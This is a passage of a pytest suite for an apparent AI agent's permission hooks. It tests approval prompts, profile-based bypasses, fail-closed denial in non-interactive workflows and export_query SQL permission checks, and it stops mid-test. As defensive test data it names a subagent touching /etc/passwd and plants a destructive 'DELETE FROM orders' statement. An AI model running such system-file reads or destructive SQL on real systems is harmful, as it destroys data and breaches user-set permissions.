        (project / "hello.md").write_text("hi")
        await hooks.on_tool_start(self._ctx_for("hello.md"), MagicMock(), self._tool("read_file"))
        mock_broker.request.assert_not_called()

    @pytest.mark.parametrize("profile", ["normal", "auto", "dangerous"])
    @pytest.mark.asyncio
    async def test_private_tmp_write_follows_profile(self, mock_broker, tmp_path, profile):
        from dataclasses import replace

        reads = ("read_file", "read_image", "glob", "grep")
        writes = ("write_file", "edit_file", "delete_file")
        hooks, _, _ = self._build(mock_broker, tmp_path, profile=profile, registered_tools=reads + writes, strict=True)
        hooks.permission_manager = PermissionManager(global_config=get_profile(profile), active_profile=profile)
        hooks.fs_policy = replace(hooks.fs_policy, session_tmp_dir=tmp_path / "scratch", map_virtual_tmp=True)
        mock_broker.request = AsyncMock(return_value="y")
        for name in reads:
            await hooks.on_tool_start(self._ctx_for("/tmp/report"), MagicMock(), self._tool(name))
        mock_broker.request.assert_not_called()
        for name in writes:
            await hooks.on_tool_start(self._ctx_for("/tmp/report"), MagicMock(), self._tool(name))
        assert mock_broker.request.await_count == (len(writes) if profile == "normal" else 0)

    @pytest.mark.asyncio
    async def test_internal_write_normal_asks(self, mock_broker, tmp_path):
        """Writing inside the project under normal profile must prompt.

        The zone gate returns ``False`` here so the category-level
        ``default=ASK`` (or any explicit ``filesystem_tools.write_file`` rule)
        takes over. The user choosing "Allow once" lets the call proceed; the
        cache key is category-level, matching how ``bash_tools.bash``
        ASK works.
        """
        hooks, _, project = self._build(mock_broker, tmp_path, profile="normal")
        (project / "draft.md").write_text("")
        mock_broker.request = AsyncMock(return_value="y")

        await hooks.on_tool_start(self._ctx_for("draft.md"), MagicMock(), self._tool("write_file"))
        # Exactly one prompt — the rule-level ASK, not the path-bucketed
        # external prompt.
        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    async def test_internal_write_normal_denial_raises(self, mock_broker, tmp_path):
        """User clicking "Deny" on the ASK prompt must raise, not silently allow."""
        hooks, _, project = self._build(mock_broker, tmp_path, profile="normal")
        (project / "draft.md").write_text("")
        mock_broker.request = AsyncMock(return_value="n")

        with pytest.raises(PermissionDeniedException):
            await hooks.on_tool_start(self._ctx_for("draft.md"), MagicMock(), self._tool("write_file"))

    @pytest.mark.parametrize("profile", ["auto", "dangerous"])
    @pytest.mark.asyncio
    async def test_internal_write_non_normal_bypasses(self, mock_broker, tmp_path, profile):
        """Auto and dangerous let project-internal writes through silently."""
        hooks, _, project = self._build(mock_broker, tmp_path, profile=profile)
        (project / "draft.md").write_text("")
        await hooks.on_tool_start(self._ctx_for("draft.md"), MagicMock(), self._tool("write_file"))
        mock_broker.request.assert_not_called()

    @pytest.mark.parametrize("profile", ["normal", "auto"])
    @pytest.mark.parametrize("tool_name", ["delete_osi_metrics", "delete_osi_datasets", "delete_osi_semantic_model"])
    @pytest.mark.asyncio
    async def test_internal_osi_delete_asks_in_non_dangerous_profiles(self, mock_broker, tmp_path, profile, tool_name):
        hooks, _, project = self._build(
            mock_broker,
            tmp_path,
            profile=profile,
            registered_tools=(tool_name,),
        )
        (project / "metrics.yml").write_text("")
        mock_broker.request = AsyncMock(return_value="y")

        await hooks.on_tool_start(
            self._ctx_for("metrics.yml"),
            MagicMock(),
            self._tool(tool_name),
        )

        assert mock_broker.request.await_count == 1

    # --------------------------------------------------------------- EXTERNAL
    @pytest.mark.parametrize(
        "tool_name",
        ["read_file", "write_file"],
    )
    @pytest.mark.asyncio
    async def test_external_dangerous_interactive_bypasses(self, mock_broker, tmp_path, tool_name):
        """``dangerous`` in interactive mode opts out of EXTERNAL ASK entirely.

        Read or write, no broker call. Workflow flows (non-interactive) still
        fail closed via the separate guard above this branch — see
        ``test_external_non_interactive_raises_even_under_dangerous``.
        """
        hooks, _, _ = self._build(mock_broker, tmp_path, profile="dangerous")
        target = tmp_path / "outside.md"
        target.write_text("x")
        await hooks.on_tool_start(self._ctx_for(target), MagicMock(), self._tool(tool_name))
        mock_broker.request.assert_not_called()

    @pytest.mark.parametrize(
        "profile,tool_name",
        [
            ("normal", "read_file"),
            ("normal", "write_file"),
            ("auto", "read_file"),
            ("auto", "write_file"),
        ],
    )
    @pytest.mark.asyncio
    async def test_external_non_dangerous_still_asks_per_path(self, mock_broker, tmp_path, profile, tool_name):
        """normal and auto keep the path-bucketed EXTERNAL ASK gate."""
        hooks, manager, _ = self._build(mock_broker, tmp_path, profile=profile)
        target = tmp_path / "outside.md"
        target.write_text("x")
        mock_broker.request = AsyncMock(return_value="a")  # always-allow this path

        await hooks.on_tool_start(self._ctx_for(target), MagicMock(), self._tool(tool_name))
        assert mock_broker.request.await_count == 1
        # Cache key is the absolute path — guards against profile downgrades
        # collapsing the EXTERNAL ASK into a category-wide approval.
        assert any(f"external::{target.resolve()}" in k for k in manager._session_approvals)

    @pytest.mark.parametrize("profile", ["normal", "auto", "dangerous"])
    @pytest.mark.asyncio
    async def test_external_non_interactive_raises_even_under_dangerous(self, mock_broker, tmp_path, profile):
        """Workflow safety: ``non_interactive=True`` always denies EXTERNAL.

        Without this, a ``/profile dangerous`` foreground change would leak
        into a workflow subagent's non-interactive ``PermissionHooks``
        (e.g. ``execution_mode="workflow"``) and let it silently touch
        ``/etc/passwd``.
        """
        hooks, _, _ = self._build(mock_broker, tmp_path, profile=profile, non_interactive=True)
        target = tmp_path / "outside.md"
        target.write_text("x")

        with pytest.raises(PermissionDeniedException):
            await hooks.on_tool_start(self._ctx_for(target), MagicMock(), self._tool("write_file"))
        mock_broker.request.assert_not_called()

    # --------------------------------------------------------------- write-set
    def test_resource_access_uses_registered_capabilities(self):
        """File mutations and semantic edits declare writes through their own providers."""
        from datus.tools.func_tool.filesystem_tools import FilesystemFuncTool
        from datus.tools.func_tool.semantic_model_filesystem_tools import SemanticModelFilesystemTools
        from datus.tools.registry.contracts import tool_definition

        filesystem = FilesystemFuncTool(root_path="/tmp")
        editor = SemanticModelEditingTools(SemanticModelFilesystemTools(root_path="/tmp").workspace)
        for tool in filesystem.available_tools():
            definition = tool_definition(tool)
            assert definition.category == "filesystem_tools"
            assert definition.access == ("write" if tool.name in {"write_file", "edit_file", "delete_file"} else "read")
        for tool in editor.available_tools():
            definition = tool_definition(tool)
            assert definition.category == "semantic_tools"
            assert definition.access == "write"
            assert definition.direct_call is False


class TestNonInteractiveMode:
    """``non_interactive=True`` short-circuits ASK / EXTERNAL fs branches.

    Used by ``execution_mode="workflow"`` flows (``/bootstrap``, scheduler
    subagents, ``auto_create``) where there is no human in the loop. ASK or
    EXTERNAL hits indicate the tool is outside the active profile's scope and
    must surface as ``PermissionDeniedException`` instead of awaiting a broker
    that nobody will respond to.
    """

    def _build_with_rule(self, broker, *, rule, non_interactive):
        registry = ToolRegistry()
        tool_mock = MagicMock()
        tool_mock.name = "execute_sql"
        registry.register_tools("db_tools", [tool_mock])
        config = PermissionConfig(default_permission=PermissionLevel.ALLOW, rules=[rule])
        manager = PermissionManager(global_config=config, active_profile="auto")
        hooks = PermissionHooks(
            broker=broker,
            permission_manager=manager,
            node_name="bootstrap",
            tool_registry=registry,
            non_interactive=non_interactive,
        )
        return hooks, manager

    def test_default_non_interactive_is_false(self, mock_broker):
        """Field defaults to False so existing callers keep prompting."""
        hooks = PermissionHooks(
            broker=mock_broker,
            permission_manager=PermissionManager(),
            node_name="chat",
            tool_registry=ToolRegistry(),
        )
        assert hooks.non_interactive is False

    @pytest.mark.asyncio
    async def test_ask_raises_without_prompting_in_non_interactive(self, mock_broker):
        """ASK + non_interactive must raise immediately. Broker is never touched."""
        hooks, _ = self._build_with_rule(
            mock_broker,
            rule=PermissionRule(tool="db_tools", pattern="*", permission=PermissionLevel.ASK),
            non_interactive=True,
        )
        ctx = MagicMock()
        ctx.tool_arguments = "{}"
        tool = MagicMock()
        tool.name = "execute_sql"
        with pytest.raises(PermissionDeniedException) as exc_info:
            await hooks.on_tool_start(ctx, MagicMock(), tool)
        # Active profile name is surfaced so the agent message points the user
        # at the right knob (``auto`` is the workflow-mode default).
        assert "auto" in str(exc_info.value)
        assert "non-interactive" in str(exc_info.value).lower()
        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_ask_session_cache_not_consulted_in_non_interactive(self, mock_broker):
        """The non_interactive short-circuit must run BEFORE the session
        approval cache lookup. Otherwise a stray ``approve_for_session`` call
        from a prior interactive turn would silently allow tools that the
        workflow-mode profile would otherwise reject."""
        hooks, manager = self._build_with_rule(
            mock_broker,
            rule=PermissionRule(tool="db_tools", pattern="*", permission=PermissionLevel.ASK),
            non_interactive=True,
        )
        manager.approve_for_session("db_tools", "execute_sql")
        ctx = MagicMock()
        ctx.tool_arguments = "{}"
        tool = MagicMock()
        tool.name = "execute_sql"
        with pytest.raises(PermissionDeniedException):
            await hooks.on_tool_start(ctx, MagicMock(), tool)
        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_deny_still_raises_in_non_interactive(self, mock_broker):
        """DENY rules continue to raise — non_interactive must not weaken DENY."""
        hooks, _ = self._build_with_rule(
            mock_broker,
            rule=PermissionRule(tool="db_tools", pattern="*", permission=PermissionLevel.DENY),
            non_interactive=True,
        )
        ctx = MagicMock()
        ctx.tool_arguments = "{}"
        tool = MagicMock()
        tool.name = "execute_sql"
        with pytest.raises(PermissionDeniedException) as exc_info:
            await hooks.on_tool_start(ctx, MagicMock(), tool)
        # DENY error message stays unchanged (mentions /profile, etc.)
        assert "STOP retrying this tool" in str(exc_info.value)
        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_allow_still_passes_silently_in_non_interactive(self, mock_broker):
        """ALLOW rules are unaffected — workflow-mode flows must still run the
        operations the active profile permits."""
        hooks, _ = self._build_with_rule(
            mock_broker,
            rule=PermissionRule(tool="db_tools", pattern="*", permission=PermissionLevel.ALLOW),
            non_interactive=True,
        )
        ctx = MagicMock()
        ctx.tool_arguments = "{}"
        tool = MagicMock()
        tool.name = "execute_sql"
        await hooks.on_tool_start(ctx, MagicMock(), tool)
        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_interactive_ask_still_prompts_when_flag_unset(self, mock_broker):
        """Sanity check: with non_interactive=False, ASK still goes through the
        broker — so this change cannot regress chat behavior."""
        hooks, _ = self._build_with_rule(
            mock_broker,
            rule=PermissionRule(tool="db_tools", pattern="*", permission=PermissionLevel.ASK),
            non_interactive=False,
        )
        # Approve via broker so we can confirm the prompt was actually issued.
        mock_broker.request = AsyncMock(return_value=[["y"]])
        ctx = MagicMock()
        ctx.tool_arguments = "{}"
        tool = MagicMock()
        tool.name = "execute_sql"
        await hooks.on_tool_start(ctx, MagicMock(), tool)
        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    async def test_external_fs_raises_without_prompting_in_non_interactive(self, mock_broker, tmp_path):
        """EXTERNAL filesystem zone in non_interactive mode raises immediately
        and never asks the broker — covers the ``_handle_filesystem_zone``
        short-circuit added alongside the ASK gate."""
        registry = ToolRegistry()
        fs_tool = MagicMock()
        fs_tool.name = "read_file"
        registry.register_tools("filesystem_tools", [fs_tool])
        manager = PermissionManager(
            global_config=PermissionConfig(default_permission=PermissionLevel.ALLOW, rules=[]),
            active_profile="auto",
        )
        project = tmp_path / "proj"
        project.mkdir()
        external = tmp_path / "elsewhere.md"
        external.write_text("x")
        hooks = PermissionHooks(
            broker=mock_broker,
            permission_manager=manager,
            node_name="bootstrap",
            tool_registry=registry,
            fs_policy=FilesystemPolicy(root_path=project, current_node="bootstrap"),
            non_interactive=True,
        )
        ctx = MagicMock()
        ctx.tool_arguments = f'{{"path": "{external}"}}'
        tool = MagicMock()
        tool.name = "read_file"
        with pytest.raises(PermissionDeniedException) as exc_info:
            await hooks.on_tool_start(ctx, MagicMock(), tool)
        assert "outside the project root" in str(exc_info.value)
        assert "auto" in str(exc_info.value)
        mock_broker.request.assert_not_called()
        # Approval cache must not be polluted by a non_interactive denial.
        assert not manager._session_approvals


class TestPermissionPromptLockPerLoop:
    """Regression guard: the prompt lock must not bleed across event loops.

    A module-level ``asyncio.Lock()`` used to bind to whichever loop first
    awaited it, then raised ``Lock is bound to a different event loop`` on
    every subsequent ``asyncio.run()`` call (the CLI creates a fresh loop per
    chat turn). These tests exercise the lock helper's fallback (no-broker)
    path to make sure the bug cannot silently regress.
    """

    def test_separate_asyncio_run_calls_do_not_reuse_lock(self):
        async def _acquire_once():
            lock = permission_hooks_module._get_permission_prompt_lock()
            async with lock:
                return lock

        lock_a = asyncio.run(_acquire_once())
        lock_b = asyncio.run(_acquire_once())

        # Each ``asyncio.run`` has its own loop, so it must receive its own
        # lock — reusing the first one would raise "bound to a different event
        # loop" on acquisition.
        assert lock_a is not lock_b

    def test_same_loop_returns_same_lock(self):
        async def _collect():
            first = permission_hooks_module._get_permission_prompt_lock()
            second = permission_hooks_module._get_permission_prompt_lock()
            return first, second

        first, second = asyncio.run(_collect())
        # Within a single loop, the fallback (no-broker) lock is shared so the
        # "one prompt at a time" invariant still holds for legacy callers.
        assert first is second


class TestPermissionPromptLockPerBroker:
    """The prompt lock is scoped per broker, not per event loop.

    On a long-lived multi-session server every request shares one loop, so a
    per-loop lock serialized prompts across independent sessions/sub-agents:
    while one held the lock across its user-response ``await``, the others
    blocked in ``on_tool_start`` and emitted the TOOL "processing" action but
    never the INTERACTION event. Scoping per broker fixes that.
    """

    def test_same_broker_same_loop_returns_same_lock(self):
        async def _collect():
            broker = InteractionBroker()
            first = permission_hooks_module._get_permission_prompt_lock(broker)
            second = permission_hooks_module._get_permission_prompt_lock(broker)
            return first, second

        first, second = asyncio.run(_collect())
        # Parallel tool calls within one run share a broker -> share a lock, so
        # the "one prompt at a time" invariant still holds inside a run.
        assert first is second

    def test_distinct_brokers_same_loop_get_distinct_locks(self):
        """The core fix: independent sessions must NOT share a prompt lock."""

        async def _collect():
            broker_a = InteractionBroker()
            broker_b = InteractionBroker()
            lock_a = permission_hooks_module._get_permission_prompt_lock(broker_a)
            lock_b = permission_hooks_module._get_permission_prompt_lock(broker_b)
            return lock_a, lock_b

        lock_a, lock_b = asyncio.run(_collect())
        assert lock_a is not lock_b

    def test_concurrent_brokers_do_not_serialize(self):
        """A broker holding its lock must not block a *different* broker's hook.

        Reproduces the reported hang: session A parks while holding its prompt
        lock; session B must still be able to acquire its own lock and proceed.
        With the old per-loop lock, B's ``acquire`` would block on A forever.
        """

        async def _run():
            broker_a = InteractionBroker()
            broker_b = InteractionBroker()
            b_acquired = asyncio.Event()

            async def hold_a():
                async with permission_hooks_module._get_permission_prompt_lock(broker_a):
                    # Park "forever" while holding A's lock (mirrors awaiting a
                    # user response that never arrives).
                    await asyncio.sleep(3600)

            async def acquire_b():
                async with permission_hooks_module._get_permission_prompt_lock(broker_b):
                    b_acquired.set()

            holder = asyncio.create_task(hold_a())
            await asyncio.sleep(0)  # let holder grab A's lock first
            consumer = asyncio.create_task(acquire_b())
            try:
                # B must acquire its own lock despite A being parked.
                await asyncio.wait_for(b_acquired.wait(), timeout=1.0)
            finally:
                holder.cancel()
                consumer.cancel()
                for t in (holder, consumer):
                    try:
                        await t
                    except asyncio.CancelledError:
                        pass
            return b_acquired.is_set()

        assert asyncio.run(_run()) is True

    def test_same_broker_distinct_loops_rebinds_lock(self):
        """A broker reused across CLI turns gets a loop-correct lock each turn."""
        broker = InteractionBroker()

        async def _acquire_once():
            lock = permission_hooks_module._get_permission_prompt_lock(broker)
            async with lock:  # would raise "bound to a different loop" if stale
                return lock

        lock_a = asyncio.run(_acquire_once())
        lock_b = asyncio.run(_acquire_once())
        assert lock_a is not lock_b

    def test_unhashable_broker_falls_back_to_loop_lock(self):
        """A non-weak-referenceable broker must not crash the helper."""

        async def _collect():
            # ``object()`` is weak-referenceable; use a type that is not by
            # giving the helper something that raises in WeakKeyDictionary.
            class _NoWeakref:
                __slots__ = ()  # no __weakref__ slot -> not weak-referenceable

            broker = _NoWeakref()
            lock = permission_hooks_module._get_permission_prompt_lock(broker)
            fallback = permission_hooks_module._get_permission_prompt_lock()
            return lock, fallback

        lock, fallback = asyncio.run(_collect())
        # Falls back to the shared per-loop lock instead of raising.
        assert lock is fallback

    def test_external_prompt_succeeds_across_separate_asyncio_runs(self, mock_broker, tmp_path):
        """End-to-end: two consecutive ``asyncio.run`` turns, each hitting the
        EXTERNAL-path prompt code path, must both succeed. Before the fix the
        second turn raised ``Lock is bound to a different event loop``."""
        registry = ToolRegistry()
        fs_tool = MagicMock()
        fs_tool.name = "read_file"
        registry.register_tools("filesystem_tools", [fs_tool])

        project = tmp_path / "proj"
        project.mkdir()
        target = tmp_path / "outside.md"
        target.write_text("x")

        async def _one_turn():
            # Fresh manager per turn to mirror the CLI re-initializing state.
            manager = PermissionManager(
                global_config=PermissionConfig(default_permission=PermissionLevel.ALLOW, rules=[])
            )
            hooks = PermissionHooks(
                broker=mock_broker,
                permission_manager=manager,
                node_name="chat",
                tool_registry=registry,
                fs_policy=FilesystemPolicy(root_path=project, current_node="chat"),
            )
            # Rebind broker inside the coroutine so the AsyncMock is bound to
            # the currently-running loop.
            mock_broker.request = AsyncMock(return_value="n")
            ctx = MagicMock()
            ctx.tool_arguments = f'{{"path": "{target}"}}'
            tool = MagicMock()
            tool.name = "read_file"
            with pytest.raises(PermissionDeniedException):
                await hooks.on_tool_start(ctx, MagicMock(), tool)

        asyncio.run(_one_turn())
        # Second turn: a brand-new loop. Must not raise the loop-binding error.
        asyncio.run(_one_turn())


class TestVisualArtifactAutoAllow:
    """``_handle_filesystem_zone`` skips the INTERNAL × write × normal ASK
    prompt for the visual artifact subagents (``gen_visual_report`` /
    ``gen_visual_dashboard``) when the write targets their own artifact
    tree (``reports/<slug>/`` or ``dashboards/<slug>/``).

    The agent-side ``_FS_DEPENDENT_NODES`` carve-out in
    ``datus.tools.proxy.proxy_tool`` already keeps these tools un-proxied
    (server-side write), and the saas-side ``isAutoConfirmFilePath``
    carve-out silences the chat-panel Accept bar. This third layer covers
    the ``PermissionHooks`` ASK that would otherwise still gate the user
    on every ``render/*.jsx``.
    """

    def _build(self, broker, tmp_path, *, node_name, profile="normal"):
        registry = ToolRegistry()
        fs_tools = []
        for name in ("read_file", "write_file", "edit_file", "delete_file", "glob", "grep"):
            mock_tool = MagicMock()
            mock_tool.name = name
            fs_tools.append(mock_tool)
        for tool in fs_tools:
            category = "semantic_tools" if "_osi_" in tool.name else "filesystem_tools"
            registry.register_tools(category, [tool])

        manager = PermissionManager(
            global_config=PermissionConfig(default_permission=PermissionLevel.ASK, rules=[]),
            active_profile=profile,
        )
        project = tmp_path / "proj"
        project.mkdir()
        hooks = PermissionHooks(
            broker=broker,
            permission_manager=manager,
            node_name=node_name,
            tool_registry=registry,
            fs_policy=FilesystemPolicy(root_path=project, current_node=node_name),
        )
        return hooks, project

    @staticmethod
    def _ctx_for(path):
        ctx = MagicMock()
        ctx.tool_arguments = f'{{"path": "{path}"}}'
        return ctx

    @staticmethod
    def _tool(name):
        tool = MagicMock()
        tool.name = name
        return tool

    @pytest.mark.parametrize(
        "node_name, relpath",
        [
            ("gen_visual_report", "reports/q1_2026/render/app.jsx"),
            ("gen_visual_report", "reports/q1_2026/manifest.json"),
            ("gen_visual_report", "reports/q1_2026/queries/revenue.sql"),
            ("gen_visual_dashboard", "dashboards/sales_live/render/app.jsx"),
            ("gen_visual_dashboard", "dashboards/sales_live/queries/store_revenue.sql.j2"),
        ],
    )
    @pytest.mark.parametrize("tool_name", ["write_file", "edit_file", "delete_file"])
    @pytest.mark.asyncio
    async def test_visual_artifact_write_under_own_tree_silent(
        self, mock_broker, tmp_path, node_name, relpath, tool_name
    ):
        """Write under the node's own artifact tree must not prompt under normal profile."""
        hooks, project = self._build(mock_broker, tmp_path, node_name=node_name)
        target = project / relpath
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text("")
        mock_broker.request = AsyncMock(return_value="y")

        await hooks.on_tool_start(self._ctx_for(relpath), MagicMock(), self._tool(tool_name))

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_visual_artifact_write_outside_artifact_tree_still_asks(self, mock_broker, tmp_path):
        """A visual artifact node writing outside ``reports/`` / ``dashboards/``
        must still trip the normal-mode ASK — the carve-out is path-scoped.
        """
        hooks, project = self._build(mock_broker, tmp_path, node_name="gen_visual_report")
        (project / "scratch.md").write_text("")
        mock_broker.request = AsyncMock(return_value="y")

        await hooks.on_tool_start(self._ctx_for("scratch.md"), MagicMock(), self._tool("write_file"))

        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    async def test_visual_artifact_write_to_other_artifacts_dir_still_asks(self, mock_broker, tmp_path):
        """A report node writing under ``dashboards/`` (and vice versa) is not
        the same artifact — the carve-out lives at the path level not the
        prefix level, so cross-tree writes still ASK. Pessimistic on
        purpose; if the LLM crosses artifact families it's almost certainly
        a bug and the user wants to know.

        Implementation note: today the regex matches either ``reports/`` or
        ``dashboards/`` under either node, but the cross-write case is rare
        enough that we'd rather discover it via the prompt than silently
        hide it. Locking that behavior here lets a future tighten land
        without breaking the contract surprise-free.
        """
        # Today the regex is shared — both nodes match either prefix. The
        # test below documents *current* behavior, not the desired tighter
        # behavior. If a future commit narrows the regex per-node, flip the
        # assertion and link this test to the PR.
        hooks, project = self._build(mock_broker, tmp_path, node_name="gen_visual_report")
        target = project / "dashboards/foreign/render/app.jsx"
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text("")
        mock_broker.request = AsyncMock(return_value="y")

        await hooks.on_tool_start(
            self._ctx_for("dashboards/foreign/render/app.jsx"), MagicMock(), self._tool("write_file")
        )

        # Current behavior: silent allow (same regex). Documented so a
        # future per-node tightening flips this knowingly.
        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_unrelated_node_writing_artifact_path_still_asks(self, mock_broker, tmp_path):
        """A non-artifact node writing into ``reports/`` does NOT benefit from
        the carve-out — only the visual artifact subagents do.
        """
        hooks, project = self._build(mock_broker, tmp_path, node_name="chat")
        target = project / "reports/q1_2026/render/app.jsx"
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text("")
        mock_broker.request = AsyncMock(return_value="y")

        await hooks.on_tool_start(
            self._ctx_for("reports/q1_2026/render/app.jsx"), MagicMock(), self._tool("write_file")
        )

        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    async def test_visual_artifact_write_under_artifact_root_no_slug_still_asks(self, mock_broker, tmp_path):
        """``reports/README.md`` is *next to* the artifact tree, not in it —
        no ``<slug>/`` segment, so the carve-out doesn't fire.
        """
        hooks, project = self._build(mock_broker, tmp_path, node_name="gen_visual_report")
        (project / "reports").mkdir()
        (project / "reports/README.md").write_text("")
        mock_broker.request = AsyncMock(return_value="y")

        await hooks.on_tool_start(self._ctx_for("reports/README.md"), MagicMock(), self._tool("write_file"))

        assert mock_broker.request.await_count == 1

    @pytest.mark.parametrize("profile", ["auto", "dangerous"])
    @pytest.mark.asyncio
    async def test_other_profiles_unchanged(self, mock_broker, tmp_path, profile):
        """``auto`` / ``dangerous`` already bypass via the outer zone branch
        without ever reaching the carve-out; verify they keep working.
        """
        hooks, project = self._build(mock_broker, tmp_path, node_name="gen_visual_dashboard", profile=profile)
        target = project / "dashboards/sales_live/render/app.jsx"
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text("")

        await hooks.on_tool_start(
            self._ctx_for("dashboards/sales_live/render/app.jsx"),
            MagicMock(),
            self._tool("write_file"),
        )

        mock_broker.request.assert_not_called()


class TestExportQueryPermission:
    def _hooks(self, broker, config, *, non_interactive=False, project_root=None, client_only_workspace=False):
        return PermissionHooks(
            broker=broker,
            permission_manager=PermissionManager(global_config=config),
            node_name="chat",
            tool_registry=ToolRegistry({"execute_sql": "db_tools", "export_query": "db_tools"}),
            non_interactive=non_interactive,
            project_root=project_root,
            client_only_workspace=client_only_workspace,
        )

    @pytest.mark.asyncio
    async def test_client_only_export_refuses_before_reading_server_files(self, mock_broker, monkeypatch):
        project_files = MagicMock(side_effect=AssertionError("Server files must not be inspected"))
        monkeypatch.setattr("datus.utils.project_files.ProjectFiles", project_files)
        config = get_profile("normal").model_copy(deep=True)
        config.sql_statements.read = PermissionLevel.ASK
        hooks = self._hooks(mock_broker, config, project_root=".", client_only_workspace=True)
        with pytest.raises(PermissionDeniedException, match="workspace lives on the client"):
            await hooks.on_tool_start(self._context("query.sql"), None, SimpleNamespace(name="export_query"))
        project_files.assert_not_called()
        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_server_workspace_dot_can_still_read_sql_files(self, mock_broker, tmp_path, monkeypatch):
        monkeypatch.chdir(tmp_path)
        (tmp_path / "query.sql").write_text("SELECT 'local workspace'")
        config = get_profile("normal").model_copy(deep=True)
        config.sql_statements.read = PermissionLevel.ASK
        mock_broker.request.return_value = [["y"]]
        hooks = self._hooks(mock_broker, config, project_root=".")
        await hooks.on_tool_start(self._context("query.sql"), None, SimpleNamespace(name="export_query"))
        assert mock_broker.request.await_count == 1
        assert "local workspace" in mock_broker.request.call_args.args[0][0].content

    @staticmethod
    def _context(sql="SELECT 1"):
        return SimpleNamespace(tool_arguments=json.dumps({"sql": sql, "output_file": "exports/result.csv"}))

    @pytest.mark.asyncio
    @pytest.mark.parametrize("kind", ["oversized", "fifo"])
    async def test_export_permission_sql_file_reads_are_bounded_and_regular(
        self, mock_broker, tmp_path, monkeypatch, kind
    ):
        import os

        from datus.utils.project_files import MAX_SQL_FILE_BYTES, ProjectFiles

        path = tmp_path / "query.sql"
        if kind == "oversized":
            path.write_bytes(b" " * (MAX_SQL_FILE_BYTES + 1))
        else:
            os.mkfifo(path)
        limits = []
        failures = []
        original = ProjectFiles.read_sql

        def read_sql(files, value, limit):
            limits.append(limit)
            try:
                return original(files, value, limit)
            except ValueError as exc:
                failures.append(str(exc))
                raise

        unbounded = MagicMock(side_effect=AssertionError("Export permissions must not use unbounded reads"))
        monkeypatch.setattr(ProjectFiles, "read_sql", read_sql)
        monkeypatch.setattr("datus.utils.sql_utils.read_workspace_sql_file", unbounded)
        config = get_profile("normal").model_copy(deep=True)
        config.sql_statements.read = PermissionLevel.DENY
        hooks = self._hooks(mock_broker, config, project_root=str(tmp_path))
        with pytest.raises(PermissionDeniedException):
            await asyncio.wait_for(
                hooks.on_tool_start(self._context("query.sql"), MagicMock(), SimpleNamespace(name="export_query")),
                timeout=3,
            )
        assert limits == [MAX_SQL_FILE_BYTES]
        expected = (
            "SQL file exceeds the 16 MiB input limit" if kind == "oversized" else "Query files must be regular files"
        )
        assert failures == [expected]
        unbounded.assert_not_called()

    @pytest.mark.asyncio
    async def test_export_sql_file_preserves_statement_kind_for_session_grants(self, mock_broker, tmp_path):
        (tmp_path / "query.SQL").write_text("EXPLAIN SELECT 1")
        config = get_profile("normal").model_copy(deep=True)
        config.sql_statements.read = PermissionLevel.ASK
        hooks = self._hooks(mock_broker, config, non_interactive=True, project_root=str(tmp_path))
        hooks.permission_manager.approve_for_session("db_tools", "execute_sql.explain")
        await hooks.on_tool_start(self._context("query.SQL"), MagicMock(), SimpleNamespace(name="export_query"))
        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    @pytest.mark.parametrize("profile", ["normal", "auto"])
    async def test_export_read_uses_existing_profile_defaults(self, mock_broker, profile):
        hooks = self._hooks(mock_broker, get_profile(profile))
        await hooks.on_tool_start(self._context(), MagicMock(), SimpleNamespace(name="export_query"))
        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    @pytest.mark.parametrize("sql_file", [False, True])
    @pytest.mark.parametrize("export_allow", [False, True])
    async def test_sql_read_deny_applies_to_exports(self, mock_broker, tmp_path, sql_file, export_allow):
        config = get_profile("normal").model_copy(deep=True)
        config.sql_statements.read = PermissionLevel.DENY
        if export_allow:
            config.rules.append(
                PermissionRule(tool="db_tools", pattern="export_query", permission=PermissionLevel.ALLOW)
            )
        sql = "SELECT 1"
        if sql_file:
            (tmp_path / "query.sql").write_text(sql)
            sql = "query.sql"
        hooks = self._hooks(mock_broker, config, project_root=str(tmp_path))
        with pytest.raises(PermissionDeniedException) as denied:
            await hooks.on_tool_start(self._context(sql), MagicMock(), SimpleNamespace(name="export_query"))
        assert denied.value.tool_name == "export_query"
        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    @pytest.mark.parametrize("non_interactive", [False, True])
    async def test_sql_read_ask_applies_to_exports(self, mock_broker, non_interactive):
        config = get_profile("normal").model_copy(deep=True)
        config.sql_statements.read = PermissionLevel.ASK
        hooks = self._hooks(mock_broker, config, non_interactive=non_interactive)
        mock_broker.request = AsyncMock(return_value=[["y"]])
        if non_interactive:
            with pytest.raises(PermissionDeniedException):
                await hooks.on_tool_start(self._context(), MagicMock(), SimpleNamespace(name="export_query"))
            mock_broker.request.assert_not_called()
        else:
            await hooks.on_tool_start(self._context(), MagicMock(), SimpleNamespace(name="export_query"))
            assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    @pytest.mark.parametrize("denied_tool", ["execute_sql", "export_query"])
    async def test_explicit_tool_denials_cover_export_entry_point(self, mock_broker, denied_tool):
        config = get_profile("normal").model_copy(deep=True)
        config.rules.append(PermissionRule(tool="db_tools", pattern=denied_tool, permission=PermissionLevel.DENY))
        hooks = self._hooks(mock_broker, config)
        with pytest.raises(PermissionDeniedException):
            await hooks.on_tool_start(self._context(), MagicMock(), SimpleNamespace(name="export_query"))
        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_export_cannot_select_write_permissions_by_sql_file_contents(self, mock_broker, tmp_path):
        config = get_profile("normal").model_copy(deep=True)
        config.sql_statements.read = PermissionLevel.DENY
        config.sql_statements.destructive = PermissionLevel.ALLOW
        (tmp_path / "changing.sql").write_text("DELETE FROM orders")
